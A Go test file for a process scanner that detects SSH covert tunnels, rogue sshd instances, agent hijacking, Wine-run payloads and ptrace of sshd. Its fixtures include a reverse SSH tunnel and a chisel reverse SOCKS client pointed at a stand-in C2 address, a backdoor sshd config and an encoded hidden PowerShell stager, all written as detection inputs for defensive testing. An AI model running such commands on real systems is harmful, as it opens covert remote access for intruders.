package procscan

import (
	"slices"
	"testing"
)

func hasProcClass(p Process, class string) bool {
	for _, f := range p.Findings {
		if f.Class == class {
			return true
		}
	}
	return false
}

func TestSSHCovertTunnelsAndRogueSSHD(t *testing.T) {
	// Benign local port forward stays clean.
	benign := detect(rawProc{
		pid: 100, comm: "ssh", exeTarget: "/usr/bin/ssh",
		cmdline: "ssh -L 8080:127.0.0.1:8080 dev@bastion",
	}, DefaultThreshold)
	if benign.Score >= DefaultThreshold {
		t.Errorf("benign ssh -L scored %d: %+v", benign.Score, benign.Findings)
	}

	// Headless reverse SSH tunnel hits threshold.
	rev := detect(rawProc{
		pid: 101, comm: "ssh", exeTarget: "/usr/bin/ssh",
		cmdline: "ssh -fN -o StrictHostKeyChecking=no -R 0.0.0.0:2222:127.0.0.1:22 c2@198.51.100.1",
	}, DefaultThreshold)
	if !hasProcClass(rev, "procscan.ssh.covert-tunnel") || rev.Score < DefaultThreshold {
		t.Errorf("reverse ssh tunnel not flagged: score=%d findings=%+v", rev.Score, rev.Findings)
	}

	// Tunnel tool from /tmp hits threshold.
	chisel := detect(rawProc{
		pid: 102, comm: "chisel", exeTarget: "/tmp/chisel",
		cmdline: "/tmp/chisel client 198.51.100.1:8000 R:socks",
	}, DefaultThreshold)
	if !hasProcClass(chisel, "procscan.ssh.tunnel-tool") || chisel.Score < DefaultThreshold {
		t.Errorf("chisel in /tmp not flagged: score=%d findings=%+v", chisel.Score, chisel.Findings)
	}

	// Rogue sshd with /tmp config hits threshold.
	rogue := detect(rawProc{
		pid: 103, comm: "sshd", exeTarget: "/usr/sbin/sshd",
		cmdline: "/usr/sbin/sshd -f /tmp/backdoor_sshd.conf -p 2222",
	}, DefaultThreshold)
	if !hasProcClass(rogue, "procscan.ssh.rogue-sshd") || rogue.Score < DefaultThreshold {
		t.Errorf("rogue sshd not flagged: score=%d findings=%+v", rogue.Score, rogue.Findings)
	}

	// Cross-user SSH_AUTH_SOCK hijacking from root shell hits threshold.
	hijack := detect(rawProc{
		pid: 104, comm: "bash", exeTarget: "/usr/bin/bash",
		hasUID: true, ruid: 0, euid: 0,
		sshAuthSock: "/tmp/ssh-XXXX/agent.1234", hasSSHSockUID: true, sshAuthSockUID: 1000,
	}, DefaultThreshold)
	if !hasProcClass(hijack, "procscan.ssh.agent-hijack") || hijack.Score < DefaultThreshold {
		t.Errorf("ssh agent hijack not flagged: score=%d findings=%+v", hijack.Score, hijack.Findings)
	}
}

func TestWineDetectionAndPayloadResolution(t *testing.T) {
	// Benign Steam/Proton game must NOT trigger dropzone or LOLBin findings.
	game := detect(rawProc{
		pid: 200, comm: "game.exe",
		exeTarget: "/home/u/.local/share/Steam/compatibilitytools.d/proton/files/bin/wine64-preloader",
		cmdline:   `C:\Program Files\Game\game.exe`,
		homeDir:   "/home/u",
	}, DefaultThreshold)
	if game.Score >= DefaultThreshold {
		t.Errorf("benign Steam/Proton game falsely flagged: score=%d findings=%+v", game.Score, game.Findings)
	}

	// Wine executing dropzone PE via Z:\tmp\beacon.exe resolves Linux path & flags.
	drop := detect(rawProc{
		pid: 201, comm: "beacon.exe",
		exeTarget: "/usr/bin/wine64-preloader",
		cmdline:   `wine64 Z:\tmp\beacon.exe`,
		homeDir:   "/home/u",
		libs:      []string{"/usr/lib/wine/x86_64-unix/ntdll.so", "/tmp/helper.dll (deleted)"},
	}, DefaultThreshold)
	if !hasProcClass(drop, "procscan.wine.dropzone-exec") {
		t.Errorf("missing procscan.wine.dropzone-exec: %+v", drop.Findings)
	}
	if !hasProcClass(drop, "procscan.wine.mapped-suspicious-pe") {
		t.Errorf("missing procscan.wine.mapped-suspicious-pe: %+v", drop.Findings)
	}
	if !slices.Contains(drop.PayloadFiles, "/tmp/beacon.exe") {
		t.Errorf("PayloadFiles = %v, want /tmp/beacon.exe", drop.PayloadFiles)
	}

	// Wine PowerShell stager flags procscan.wine.lolbin.
	ps := detect(rawProc{
		pid: 202, comm: "powershell.exe",
		exeTarget: "/usr/bin/wine64-preloader",
		cmdline:   `C:\windows\system32\powershell.exe -nop -w hidden -enc JABjAD0ATgBlAHcALQBPAGIAagBlAGMAdAA=`,
	}, DefaultThreshold)
	if !hasProcClass(ps, "procscan.wine.lolbin") || ps.Score < DefaultThreshold {
		t.Errorf("Wine PowerShell stager not flagged: score=%d findings=%+v", ps.Score, ps.Findings)
	}
}

func TestCredentialTargetPtraceEscalation(t *testing.T) {
	// Ordinary process being traced remains score 2 context.
	ordinary := detect(rawProc{
		pid: 300, comm: "myapp", exeTarget: "/usr/bin/myapp", tracerPID: 999,
	}, DefaultThreshold)
	if !hasProcClass(ordinary, "procscan.inject.traced") || ordinary.Score != 2 {
		t.Errorf("ordinary traced process = score %d findings %+v", ordinary.Score, ordinary.Findings)
	}

	// sshd being ptraced escalates to score 8 credential-target injection.
	sshd := detect(rawProc{
		pid: 301, comm: "sshd", exeTarget: "/usr/sbin/sshd", tracerPID: 999,
	}, DefaultThreshold)
	if !hasProcClass(sshd, "procscan.inject.credential-target") || sshd.Score < DefaultThreshold {
		t.Errorf("traced sshd not escalated: score=%d findings=%+v", sshd.Score, sshd.Findings)
	}
}
